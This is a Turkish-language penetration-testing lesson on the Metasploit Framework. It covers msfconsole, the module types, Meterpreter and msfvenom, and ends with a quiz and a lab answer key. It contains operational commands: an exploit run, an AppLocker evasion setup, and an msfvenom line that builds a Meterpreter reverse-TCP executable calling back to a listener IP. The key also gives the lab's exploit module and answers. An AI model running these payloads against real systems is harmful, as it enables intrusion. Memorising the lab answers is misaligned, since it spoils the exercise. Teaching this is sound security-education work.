# Hafta 03 — Ders 04: Metasploit Framework Kullanımı

> **Kapsam:** Metasploit Mimarisi (Pro vs. Framework), Temel Terminoloji, MSFConsole Komutları, Modül Türleri (Auxiliary, Exploit, Payload, Post-Exploitation, Encoders, Nops, Evasion), Meterpreter, MSFVenom ve Bölüm Sonu Değerlendirme Soruları (11 Bölüm).

## İçindekiler

1. [Giriş ve Metasploit Ekosistemi](#1-giriş-ve-metasploit-ekosistemi)
2. [MSFConsole ve Temel Komutlar](#2-msfconsole-ve-temel-komutlar)
3. [Auxiliary (Yardımcı) Modüller](#3-auxiliary-yardımcı-modüller)
4. [Exploit Modülleri](#4-exploit-modülleri)
5. [Payload Modülleri ve Türleri](#5-payload-modülleri-ve-türleri)
6. [Exploit Sonrası (Post-Exploitation)](#6-exploit-sonrası-post-exploitation)
7. [Kodlayıcılar (Encoders)](#7-kodlayıcılar-encoders)
8. [Nops (No Operation) Modülleri](#8-nops-no-operation-modülleri)
9. [Evasion (Kaçınma) Modülleri](#9-evasion-kaçınma-modülleri)
10. [Meterpreter](#10-meterpreter)
11. [MSFVenom](#11-msfvenom)
12. [Bölüm Sonu Değerlendirme Sınavı ve Cevap Anahtarı](#12-bölüm-sonu-değerlendirme-sınavı-ve-cevap-anahtarı)

---

## 1. Giriş ve Metasploit Ekosistemi

2003 yılında HD Moore tarafından başlatılan ve 2009 yılında Rapid7 tarafından devralınan **Metasploit**, güvenlik açıklarını değerlendirmek, doğrulamak ve savunma mekanizmalarını test etmek amacıyla geliştirilmiş kapsamlı bir güvenlik testi platformudur.

### Metasploit Pro vs. Metasploit Framework

* **Metasploit Pro (Ticari Sürüm):** Web arayüzü (`https://localhost:3790`) ve özel Pro Console üzerinden çalışır. Otomatik görev zincirleri, sosyal mühendislik kampanyaları, Nexpose entegrasyonu, VPN pivoting ve gelişmiş raporlama gibi kurumsal özellikler sunar.
* **Metasploit Framework (Açık Kaynak Sürüm):** Geniş modül ve güvenlik açığı veritabanına sahip, komut satırı (`msfconsole`) odaklı açık kaynaklı sürümdür.

### Temel Terminoloji ve Bileşenler

| Kavram | Açıklama |
| :--- | :--- |
| **Modül** | Belirli bir güvenlik testi görevini yerine getirmek üzere tasarlanmış bağımsız yazılım bileşeni (Exploit, Auxiliary, Post, Payload vb.). |
| **Exploit** | Bir sistemdeki güvenlik açığından yararlanarak hedef sisteme erişim sağlayan program. |
| **Payload** | Bir exploit başarılı olduğunda hedef sistemde çalıştırılmak üzere tasarlanmış kod parçası. |
| **Auxiliary** | Zafiyet taraması, bilgi toplama veya servis durumu analizi gibi doğrudan erişim amacı taşımayan destekleyici modüller. |
| **Shellcode** | Hedef sistemde düşük seviyeli komutlar çalıştırmak için kullanılan makine kodu dizisi. |
| **Meterpreter** | Tamamen RAM üzerinde çalışan, dosya transferi, süreç yönetimi ve ağ yönlendirme gibi özellikler sunan gelişmiş etkileşimli payload. |
| **Bind Shell** | Hedef sistemde bir dinleyici port açarak test uzmanının bu porta bağlanmasını bekleyen kabuk türü. |
| **Reverse Shell** | Hedef sistemin test uzmanının dinlemedeki makinesine geri bağlantı kurmasını sağlayan kabuk türü. |

---

## 2. MSFConsole ve Temel Komutlar

**MSFConsole**, Metasploit Framework'ün tüm modüllerine ve yapılandırma seçeneklerine erişim sağlayan ana komut satırı arayüzüdür.

```bash
# Standart başlatma
msfconsole

# Açılış banner'ı olmadan sessiz başlatma
msfconsole -q
```

### Temel MSFConsole Komutları

| Komut | İşlevi |
| :--- | :--- |
| `help` | Genel yardım menüsünü veya seçili modüle ait komutları listeler. |
| `search <anahtar_kelime>` | Modül veritabanında arama yapar (`-S` ile regex filtreleme, `-s` ile sıralama, `-o` ile CSV çıktısı alınabilir). |
| `use <numara_veya_yol>` | Arama sonucundaki sıra numarası veya tam modül yolu ile modülü seçer. |
| `info` | Seçili modülün açıklamasını, hedeflerini, yazarını ve referanslarını gösterir. |
| `options` | Modülün çalıştırılması için gereken parametreleri listeler (`Required` sütunu `yes` olanlar zorunludur). |
| `show <tür>` | `exploits`, `payloads`, `auxiliary`, `encoders`, `nops`, `evasion` veya `options` listelerini görüntüler. |
| `set` / `get` / `unset` | Modül parametrelerine değer atar, mevcut değeri görüntüler veya sıfırlar (`setg` global atama yapar). |
| `advanced` | Etkin modülün gelişmiş yapılandırma seçeneklerini gösterir. |
| `check` | Destekleyen modüllerde hedef sistemin zafiyete sahip olup olmadığını istismar etmeden kontrol eder. |
| `exploit` / `run` | Yapılandırılan modülü başlatır. |
| `back` | Seçili modülden çıkarak ana konsola döner. |
| `sessions` | Açık olan oturumları listeler ve yönetir. |
| `history` | Konsol komut geçmişini gösterir. |

---

## 3. Auxiliary (Yardımcı) Modüller

Hedef sistemi doğrudan istismar etmeden bilgi toplama, tarama, analiz ve doğrulama işlemlerini yürütür:

* **Tarama ve Keşif:** Ağ servislerini ve bilinen zafiyetleri tarama.
* **Veri Toplama:** Hedef servislerden metadata ve sayfa başlığı gibi bilgileri derleme (ör. `auxiliary/scanner/http/scraper`).
* **Analiz:** Kimlik doğrulama ve şifre dayanıklılığı testleri.
* **Sunucu Desteği:** SMB, FTP veya HTTP gibi protokoller için sahte/yardımcı sunucular başlatma.

---

## 4. Exploit Modülleri

Zafiyet içeren hedef sistemlerde ilgili güvenlik açığını doğrulamak ve erişim sağlamak amacıyla kullanılan modüllerdir.

### Temel Yapılandırma Parametreleri

* **`RHOSTS`:** Hedef makinenin IP adresi veya IP aralığı.
* **`RPORT`:** Hedef servisin çalıştığı port numarası.
* **`TARGETURI`:** Web tabanlı uygulamalarda zafiyetli dizin veya uç nokta yolu.
* **`PAYLOAD`:** Başarılı erişim sonrası çalıştırılacak yük (modül seçildiğinde uyumlu bir varsayılan payload atanır).
* **`LHOST` / `LPORT`:** Ters bağlantı (reverse) senaryolarında dinleyici makinenin IP adresi ve portu.

```text
msf6 > search type:exploit supervisor
msf6 > use exploit/linux/http/supervisor_xmlrpc_exec
msf6 exploit(linux/http/supervisor_xmlrpc_exec) > options
msf6 exploit(linux/http/supervisor_xmlrpc_exec) > check
msf6 exploit(linux/http/supervisor_xmlrpc_exec) > exploit
```

---

## 5. Payload Modülleri ve Türleri

Payload modülleri `modules/payloads/{singles,stages,stagers}/<platform>` dizin yapısında tutulur ve üç ana mimariye ayrılır:

1. **Tekiller (Singles):** Kendi kendine yeten, tek aşamada çalışan bağımsız payload'lardır (`<platform>/[arch]/<payload>`). Metasploit dışı araçlarla (ör. Netcat) da kullanılabilir.
2. **Stagers:** Hedef ile dinleyici arasında küçük ve kararlı bir ağ bağlantısı kurarak asıl büyük payload aşamasını belleğe aktaran ara bileşendir.
3. **Aşamalar (Stages):** Stager tarafından indirilen ve Meterpreter veya VNC Injection gibi gelişmiş özellikler barındıran ana bileşendir (`<platform>/[arch]/<stage>/<stager>`).

### Payload Oluşturma (`generate`)

```text
msf6 > show payloads
msf6 > use payload/linux/x64/shell_bind_tcp
msf6 payload(linux/x64/shell_bind_tcp) > generate -f python LHOST=127.0.0.1
```

* `-b`: Kaçınılacak kötü karakterler (`'\x00\xff'`).
* `-e` / `-i`: Kullanılacak encoder ve kodlama tekrar sayısı.
* `-f`: Çıktı formatı (`python`, `c`, `elf`, `exe`, `raw`, `powershell` vb.).
* `-o`: Çıktının kaydedileceği dosya adı.

---

## 6. Exploit Sonrası (Post-Exploitation)

Erişim sağlandıktan ve aktif bir oturum açıldıktan sonra hedef sistem hakkında bilgi toplamak, iç ağları analiz etmek ve yapılandırma incelemesi yapmak için kullanılır.

### Uygulama Akışı

1. Aktif Meterpreter oturumu `background` (veya `CTRL+Z`) ile arka plana alınır.
2. `sessions` komutu ile aktif oturumun `ID` numarası öğrenilir.
3. İlgili post modülü seçilir (ör. `use post/linux/gather/enum_system`).
4. `set SESSION <id>` komutu ile oturum bağlanır ve `run` ile çalıştırılır.

---

## 7. Kodlayıcılar (Encoders)

Payload içeriğini belirli algoritmalarla yeniden düzenleyerek iki temel amaca hizmet eder:

1. **Kötü Karakterleri (Bad Characters) Maskeleme:** String sonlandırıcı `\x00` (null byte) gibi payload akışını bozan karakterleri ortadan kaldırır.
2. **İmza Tabanlı Tespiti Zorlaştırma:** Statik antivirüs ve IDS imzalarının doğrudan eşleşmesini engeller.

```text
msf6 > show encoders
msf6 payload(...) > set encoder <encoder_adi>
```

---

## 8. Nops (No Operation) Modülleri

İşlemciye herhangi bir işlem yapmadan bir sonraki komuta geçmesi talimatını veren **NOP (`\x90`)** komut dizileridir. Bellek adreslerinin tam olarak öngörülemediği durumlarda exploit kodunun önüne **NOP Sled** yerleştirilerek yürütme akışının payload'a güvenilir şekilde kayması sağlanır.

```text
msf6 > show nops
msf6 payload(...) > set NOP <nop_modulu>
```

---

## 9. Evasion (Kaçınma) Modülleri

Uygulama beyaz listeleme politikalarını (ör. Windows AppLocker) ve uç nokta güvenlik yazılımlarını atlatacak biçimde payload üretmek için kullanılır.

```text
msf6 > show evasion
msf6 > use evasion/windows/applocker_evasion_msbuild
msf6 evasion(windows/applocker_evasion_msbuild) > set PAYLOAD windows/x64/meterpreter_reverse_tcp
msf6 evasion(windows/applocker_evasion_msbuild) > set LHOST 172.20.5.144
msf6 evasion(windows/applocker_evasion_msbuild) > run
```

---

## 10. Meterpreter

**Meterpreter**, bellek içi DLL enjeksiyonu (Reflective DLL Injection) kullanarak tamamen **RAM üzerinde** çalışan, diske dosya yazmayan ve şifreli (TLS/TLV protokolü) iletişim kuran gelişmiş bir payload'dır.

### Sık Kullanılan Meterpreter Komutları

* **Oturum ve Sistem:** `help`, `background` (`bg`), `sessions`, `sysinfo`, `getuid`, `getpid`, `ps`, `kill`, `shell`, `execute`, `exit`.
* **Dosya Sistemi:** `pwd`, `ls` (`dir`), `cd`, `cat`, `download`, `upload`, `search`, `mkdir`, `rm`, `chmod`.
* **Ağ Yönetimi:** `ifconfig` (`ipconfig`), `netstat`, `arp`, `route`, `portfwd`.
* **Çoklu Ortam:** `webcam_list`, `webcam_snap`, `mic_list`, `mic_start`.

---

## 11. MSFVenom

8 Haziran 2015 itibarıyla eski `msfpayload` ve `msfencode` araçlarının tek bir komut satırı aracında birleştirilmiş halidir. Farklı işletim sistemleri ve mimariler için bağımsız çalıştırılabilir payload dosyaları üretir.

### Temel Kullanım Sözdizimi

```bash
msfvenom -p <payload> LHOST=<dinleyici-ip> LPORT=<dinleyici-port> -f <format> -o <cikti-dosyasi>
```

### Örnek Kullanım

```bash
# Windows için Meterpreter reverse TCP çalıştırılabilir dosyası üretimi
msfvenom -p windows/meterpreter/reverse_tcp LHOST=172.20.5.187 LPORT=1337 -f exe -o meterpreter_shell.exe
```

---

## 12. Bölüm Sonu Değerlendirme Sınavı ve Cevap Anahtarı

### Kavramsal ve Komut Tabanlı Sorular (Soru 1–12)

| Soru | Soru Metni | Doğru Cevap | Açıklama |
| :--- | :--- | :--- | :--- |
| **1** | Hedef sisteme izinsiz erişim sağlamak amacıyla güvenlik açıklarından yararlanan programa ne isim verilir? | **`Exploit`** | Güvenlik açıklarını kullanarak sisteme erişim sağlayan modüldür. |
| **2** | Bir exploitin başarıyla çalıştırılmasını takiben, hedef sistemde yürütülmek üzere tasarlanmış olan kod parçasına ne ad verilir? | **`Payload`** | Erişim sağlandıktan sonra hedefte çalıştırılan koddur. |
| **3** | Zafiyet taraması ve servis reddi gibi dolaylı saldırı görevlerini yerine getiren yardımcı modüllere ne ad verilir? | **`Auxiliary`** | Tarama, analiz ve bilgi toplama görevlerini yürüten yardımcı modüllerdir. |
| **4** | Etkileşimli kabuk sağlama, dosya transferi, kullanıcı hesaplarından parola hash'leri alma ve diğer ağlara geçiş yapma gibi çeşitli işlevlere sahip olan payload türüne ne ad verilir? | **`Meterpreter`** | RAM üzerinde çalışan çok fonksiyonlu etkileşimli payload'dır. |
| **5** | Sömürülen bir sistemde dinleyici oluşturarak, bu dinleyiciye saldırgan makinenin bağlanmasını bekleyen shell türüne ne ad verilir? | **`Bind`** | Hedefte port açarak dışarıdan bağlantı bekleyen kabuk modelidir. |
| **6** | Saldırgan makineden bir komut istemi olarak geri bağlantı kuran shell türüne ne ad verilir? | **`Reverse`** | Hedef makinenin dinleyiciye geri bağlantı kurduğu kabuk modelidir. |
| **7** | Metasploit Framework komut satırı arayüzüne erişmek için kullanılacak komut nedir? | **`msfconsole`** | Metasploit Framework konsolunu başlatır. |
| **8** | Zararlı yazılım dosyaları oluşturmayı ve farklı işletim sistemleri için uyarlamayı sağlayan Metasploit Framework uygulamasının adı nedir? | **`MSFvenom`** | Platforma özgü payload üretimi ve kodlama işlemlerini tek araçta birleştirir. |
| **9** | MSFConsole'da aktif oturumları göstermek için hangi komut kullanılır? | **`sessions`** | Arka plandaki ve aktif oturumların listesini görüntüler. |
| **10** | MSFConsole'da `exploit` komutuna alternatif olarak kullanılabilecek komut nedir? | **`run`** | Seçili modülü başlatmak için `exploit` yerine kullanılabilir. |
| **11** | Meterpreter ortamında hedef sistem hakkında bilgi toplamak için kullanılan komut nedir? | **`sysinfo`** | Hedef makinenin işletim sistemi, mimarisi ve makine adı bilgilerini getirir. |
| **12** | Meterpreter ortamında hedef sistemin komut satırına erişim sağlamak için kullanılan komut nedir? | **`shell`** | Meterpreter oturumundan işletim sisteminin standart komut kabuğuna geçiş yapar. |

### Uygulamalı Değerlendirme Soruları (Soru 13–15)

| Soru | Soru Metni | Doğru Cevap | Doğrulama Yöntemi |
| :--- | :--- | :--- | :--- |
| **13** | Apache Solr hizmetinin eski bir sürümünün kullanılmasından kaynaklanan Uzaktan Kod Yürütme güvenlik açığına yönelik Metasploit exploit modülü nedir? | **`exploit/multi/http/solr_velocity_rce`** | `8983/tcp` üzerinde tespit edilen Apache Solr 8.2.0 sürümüne karşılık gelen Velocity RCE modülü. |
| **14** | Hedef sistemde elde edilen shell üzerinden aktif kullanıcının kullanıcı adı nedir? | **`solr`** | Açılan oturumda `getuid` (`Server username: solr`) komutu ile doğrulanmıştır. |
| **15** | `/home/favorite_book.txt` dosyasında belirtilen favori kitabın adı nedir? | **`RobinsonCrusoe`** | Oturum üzerinden `cat /home/favorite_book.txt` komutu ile okunmuştur. |